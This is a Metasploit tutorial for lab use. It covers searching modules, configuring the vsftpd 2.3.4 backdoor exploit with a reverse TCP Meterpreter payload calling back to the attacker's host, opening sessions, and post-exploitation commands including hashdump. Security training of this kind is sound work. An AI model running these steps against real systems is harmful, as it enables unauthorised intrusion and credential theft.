## The framework is a database, not magic

Metasploit is a collection of exploits, payloads and post-exploitation modules
with a consistent interface. The skill is not memorising modules; it is
searching the database, configuring options correctly and reading the output.

This tutorial covers the workflow from `msfconsole` to a session, and the
habits that keep you from spraying exploits at the wrong target.

## Learning objectives

- Search and select modules responsibly.
- Configure options and payloads correctly.
- Run an exploit and handle a session.
- Use `searchsploit` for quick lookups.
- Document what you ran and why.

## Prerequisites

- Metasploit Framework installed (Kali Linux, or `apt install metasploit-framework`).
- A lab target with a known vulnerability.
- `nmap` for service enumeration.
- Permission to exploit the target.

## Step 1 — Start msfconsole

```bash
msfconsole
```

First run may take a minute while the database initialises. You will see the
`msf6 >` prompt.

## Step 2 — Search for a module

Use `search` with keywords, not CVE numbers you have not verified:

```text
msf6 > search vsftpd
msf6 > search type:exploit platform:linux
```

The output lists modules with their rank. Prefer modules with a higher rank
(Excellent, Great) and a description that matches your target's version.

To see details before using one:

```text
msf6 > info exploit/unix/ftp/vsftpd_234_backdoor
```

Read the description, the required options and the payloads it supports.

## Step 3 — Select and configure

```text
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 > show options
```

Set the required options:

```text
msf6 > set RHOSTS 10.10.10.5
msf6 > set RPORT 21
```

If the module needs a payload, check `show payloads` and set one:

```text
msf6 > set PAYLOAD linux/x86/meterpreter/reverse_tcp
msf6 > set LHOST your-vpn-ip
msf6 > set LPORT 4444
```

## Step 4 — Run the exploit

```text
msf6 > run
```

Or `exploit` for a foreground run. Watch the output:

- `[*] Started reverse TCP handler` means your listener is ready.
- `[*] Sending exploit...` means the payload was delivered.
- `[*] Meterpreter session 1 opened` means you have a shell.

If it fails, read the error. Common causes: wrong version, wrong port, target
patched, or payload blocked by a firewall.

## Step 5 — Work with a session

Once you have a session:

```text
msf6 exploit(...) > sessions -l
msf6 exploit(...) > sessions -i 1
```

Inside Meterpreter:

```text
meterpreter > sysinfo
meterpreter > getuid
meterpreter > shell
```

`sysinfo` tells you the OS and architecture. `getuid` tells you the user. `shell`
drops you into a normal shell for commands the framework does not wrap.

## Step 6 — searchsploit for quick lookups

Before firing a Metasploit module, check if a simpler exploit exists:

```bash
searchsploit vsftpd 2.3.4
```

`searchsploit` searches the Exploit-DB mirror installed with Metasploit. It is
faster than `search` for a known version, and it shows manual exploits that
Metasploit does not wrap.

## Step 7 — Post-exploitation (carefully)

Once you have a session, decide what you need:

- `getsystem` tries privilege escalation (Windows).
- `hashdump` dumps local hashes (needs SYSTEM).
- `migrate` moves the session to a more stable process.

Do not run every post module. Each one is noisy and can crash the target.
Document what you ran and what it returned.

## Common mistakes

- Running `search` with a CVE you have not confirmed on the target.
- Forgetting to set `LHOST` to your VPN IP, so the payload cannot call back.
- Using a payload that does not match the target architecture.
- Leaving sessions open after the test.
- Treating a successful exploit as the end; you still need to prove impact.

## Practice lab

1. Start `msfconsole` and search for a module matching a lab service.
2. Read `info` for two candidate modules and choose one.
3. Configure `RHOSTS`, `RPORT`, `LHOST` and `LPORT`.
4. Run the exploit and confirm a session opens.
5. Run `sysinfo`, `getuid` and `shell` inside the session.
6. Use `searchsploit` to find a manual exploit for the same service and note
the difference.

## Further reading

- Metasploit Unleashed — https://www.offsec.com/metasploit-unleashed/
- Rapid7 Metasploit documentation — https://docs.rapid7.com/metasploit/
- Exploit-DB — https://www.exploit-db.com/
